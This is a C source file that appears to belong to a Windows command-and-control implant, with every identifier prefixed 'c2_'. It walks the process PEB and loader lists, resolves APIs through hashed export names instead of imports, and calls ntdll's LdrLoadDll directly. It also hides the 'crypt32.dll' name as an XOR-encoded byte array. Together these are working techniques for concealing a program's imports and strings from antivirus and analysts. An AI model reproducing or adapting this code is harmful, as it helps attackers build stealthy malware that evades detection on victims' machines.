/*
 * ndll.c — indirect module lookup for the Windows backend.
 *
 * Module handles come from the PEB loader lists; a missing dependency is
 * loaded through ntdll's LdrLoadDll, whose address is found by parsing ntdll's
 * export table. Exports are resolved by parsing IMAGE_EXPORT_DIRECTORY
 * directly and comparing DJB2 hashes of the names.
 */

#define WIN32_LEAN_AND_MEAN

#include "ndll.h"

#include "api_hash.h"
#include "pe_export.h"

#include <windows.h>

#include <stdatomic.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

#ifdef C2_PE_TRACE
#define ND_TRACE(...)                                                          \
  do {                                                                         \
    fprintf(stderr, __VA_ARGS__);                                              \
    fflush(stderr);                                                            \
  } while (0)
#else
#define ND_TRACE(...)                                                          \
  do {                                                                         \
  } while (0)
#endif

typedef struct {
  USHORT Length;
  USHORT MaximumLength;
  PWSTR Buffer;
} UNICODE_STRING;
#include <string.h>

typedef struct {
  LIST_ENTRY InMemoryOrderLinks;
  void *Reserved1[2];
  void *DllBase;
  void *EntryPoint;
  ULONG SizeOfImage;
  UNICODE_STRING FullDllName;
  UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY_LOCAL;

void *c2_win_peb(void) {
#if defined(_M_ARM64) || defined(__aarch64__)
  return *(void **)((char *)NtCurrentTeb() + 0x60);
#elif defined(_WIN64)
  return (void *)__readgsqword(0x60);
#else
  return (void *)__readfsdword(0x30);
#endif
}

HANDLE c2_win_process_heap(void) {
  void *pe = c2_win_peb();
  if (pe == NULL)
    return NULL;
#ifdef _WIN64
  return *(HANDLE *)((char *)pe + 0x30);
#else
  return *(HANDLE *)((char *)pe + 0x18);
#endif
}

uint32_t c2_win_hash_ascii(const char *name) {
  uint32_t h = 1572;
  if (name == NULL)
    return 0;
  for (const unsigned char *p = (const unsigned char *)name; *p != 0; p++) {
    unsigned char c = *p;
    if (c >= 'A' && c <= 'Z')
      c = (unsigned char)(c + 32);
    h = ((h << 5) + h) + c;
  }
  return h;
}

uint32_t c2_win_hash_wide(const WCHAR *name) {
  uint32_t h = 1572;
  if (name == NULL)
    return 0;
  for (const WCHAR *p = name; *p != 0; p++) {
    WCHAR c = *p;
    if (c >= 'A' && c <= 'Z')
      c = (WCHAR)(c + 32);
    h = ((h << 5) + h) + (uint32_t)c;
  }
  return h;
}

typedef struct {
  ULONG Length;
  BOOLEAN Initialized;
  PVOID SsHandle;
  LIST_ENTRY InLoadOrderModuleList;
  LIST_ENTRY InMemoryOrderModuleList;
} PEB_LDR_LOCAL;

typedef struct {
#ifdef _WIN64
  BYTE Reserved[0x18];
#else
  BYTE Reserved[0x0c];
#endif
  PEB_LDR_LOCAL *Ldr;
} PEB_LOCAL;

void *c2_win_module_find_hash(uint32_t hash) {
  if (hash == 0)
    return NULL;
  PEB_LOCAL *pe = (PEB_LOCAL *)c2_win_peb();
  if (pe == NULL || pe->Ldr == NULL)
    return NULL;
  LIST_ENTRY *head = &pe->Ldr->InMemoryOrderModuleList;
  for (LIST_ENTRY *e = head->Flink; e != head; e = e->Flink) {
    LDR_DATA_TABLE_ENTRY_LOCAL *m =
        (LDR_DATA_TABLE_ENTRY_LOCAL *)((char *)e -
                                       offsetof(LDR_DATA_TABLE_ENTRY_LOCAL,
                                                InMemoryOrderLinks));
    if (m->BaseDllName.Buffer != NULL &&
        c2_win_hash_wide(m->BaseDllName.Buffer) == hash)
      return m->DllBase;
  }
  return NULL;
}

void *c2_win_module_find(const char *name) {
  return c2_win_module_find_hash(c2_win_hash_ascii(name));
}

typedef struct {
  unsigned depth;
} forward_ctx;

static void *lookup_internal(void *base, uint32_t hash, unsigned ordinal,
                             forward_ctx *fwd);

static void *resolve_forward(void *vctx, const char *module, const char *symbol,
                             unsigned ordinal) {
  forward_ctx *ctx = (forward_ctx *)vctx;
  if (ctx == NULL || ctx->depth >= 8)
    return NULL;
  void *target = c2_win_module_load(module);
  if (target == NULL)
    return NULL;
  forward_ctx next = {ctx->depth + 1};
  if (symbol != NULL)
    return lookup_internal(target, c2_pe_hash_ascii(symbol), 0, &next);
  return lookup_internal(target, 0, ordinal, &next);
}

static void *lookup_internal(void *base, uint32_t hash, unsigned ordinal,
                             forward_ctx *fwd) {
  if (base == NULL)
    return NULL;
  size_t size = c2_pe_image_size(base);
  if (size == 0)
    return NULL;
  return c2_pe_export_lookup((const uint8_t *)base, size, hash, ordinal,
                             resolve_forward, fwd);
}

void *c2_win_module_symbol_hash(void *base, uint32_t hash, unsigned ordinal) {
  forward_ctx fwd = {0};
  return lookup_internal(base, hash, ordinal, &fwd);
}

void *c2_win_module_symbol(void *base, const char *name, unsigned ordinal) {
  forward_ctx fwd = {0};
  return lookup_internal(base, c2_pe_hash_ascii(name), ordinal, &fwd);
}

typedef LONG(NTAPI *ldr_load_fn)(PWSTR path, ULONG flags, UNICODE_STRING *name,
                                 HMODULE *out);
typedef LONG(NTAPI *ldr_unload_fn)(HMODULE module);

static ldr_load_fn g_ldr_load;
static ldr_unload_fn g_ldr_unload;
static atomic_flag g_ldr_lock = ATOMIC_FLAG_INIT;
static atomic_int g_ldr_ready;

static void load_ldr(void) {
  if (atomic_load_explicit(&g_ldr_ready, memory_order_acquire))
    return;
  while (atomic_flag_test_and_set_explicit(&g_ldr_lock, memory_order_acquire))
    ;
  if (atomic_load_explicit(&g_ldr_ready, memory_order_relaxed)) {
    atomic_flag_clear_explicit(&g_ldr_lock, memory_order_release);
    return;
  }

  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  if (ntdll != NULL) {
    g_ldr_load =
        (ldr_load_fn)c2_win_module_symbol_hash(ntdll, C2_HASH_LDRLOADDLL, 0);
    g_ldr_unload = (ldr_unload_fn)c2_win_module_symbol_hash(
        ntdll, C2_HASH_LDRUNLOADDLL, 0);
    if (g_ldr_load != NULL && g_ldr_unload != NULL)
      atomic_store_explicit(&g_ldr_ready, 1, memory_order_release);
    ND_TRACE("[ndll] ntdll=%p LdrLoadDll=%p LdrUnloadDll=%p\n", ntdll,
             (void *)g_ldr_load, (void *)g_ldr_unload);
  } else {
    ND_TRACE("[ndll] ntdll not found in PEB\n");
  }
  atomic_flag_clear_explicit(&g_ldr_lock, memory_order_release);
}

static void *load_wide(const WCHAR *wide, size_t n) {
  load_ldr();
  if (g_ldr_load == NULL || n == 0 || n >= 256)
    return NULL;
  UNICODE_STRING u;
  u.Length = (USHORT)(n * sizeof(WCHAR));
  u.MaximumLength = (USHORT)((n + 1) * sizeof(WCHAR));
  u.Buffer = (PWSTR)wide;
  HMODULE module = NULL;
  LONG status = g_ldr_load(NULL, 0, &u, &module);
  if (status != 0 || module == NULL)
    return NULL;
  return (void *)module;
}

static const uint8_t g_crypt32_name_xor[] = {0x39, 0x28, 0x23, 0x2a, 0x2e, 0x69,
                                             0x68, 0x74, 0x3e, 0x36, 0x36};

void *c2_win_load_crypt32(void) {
  return c2_win_module_load_xor(C2_HASH_MOD_CRYPT32, g_crypt32_name_xor,
                                sizeof(g_crypt32_name_xor), 0x5a);
}

void *c2_win_module_load_xor(uint32_t hash, const uint8_t *name, size_t len,
                             uint8_t key) {
  void *found = c2_win_module_find_hash(hash);
  if (found != NULL)
    return found;
  if (name == NULL || len == 0 || len >= 256)
    return NULL;
  WCHAR wide[256];
  for (size_t i = 0; i < len; i++) {
    char c = (char)(name[i] ^ key);
    if (c >= 'A' && c <= 'Z')
      c = (char)(c + 32);
    wide[i] = (WCHAR)(unsigned char)c;
  }
  wide[len] = 0;
  return load_wide(wide, len);
}

void *c2_win_module_load(const char *name) {
  if (name == NULL || name[0] == '\0')
    return NULL;
  uint32_t hash = c2_win_hash_ascii(name);
  void *found = c2_win_module_find_hash(hash);
  if (found != NULL)
    return found;
  size_t n = 0;
  while (n < 256 && name[n] != '\0')
    n++;
  WCHAR wide[256];
  if (n >= sizeof(wide) / sizeof(wide[0]))
    return NULL;
  for (size_t i = 0; i < n; i++) {
    char c = name[i];
    if (c >= 'A' && c <= 'Z')
      c = (char)(c + 32);
    wide[i] = (WCHAR)(unsigned char)c;
  }
  wide[n] = 0;
  return load_wide(wide, n);
}

void c2_win_module_release(void *base) {
  if (base == NULL)
    return;
  load_ldr();
  if (g_ldr_unload != NULL)
    (void)g_ldr_unload((HMODULE)base);
}
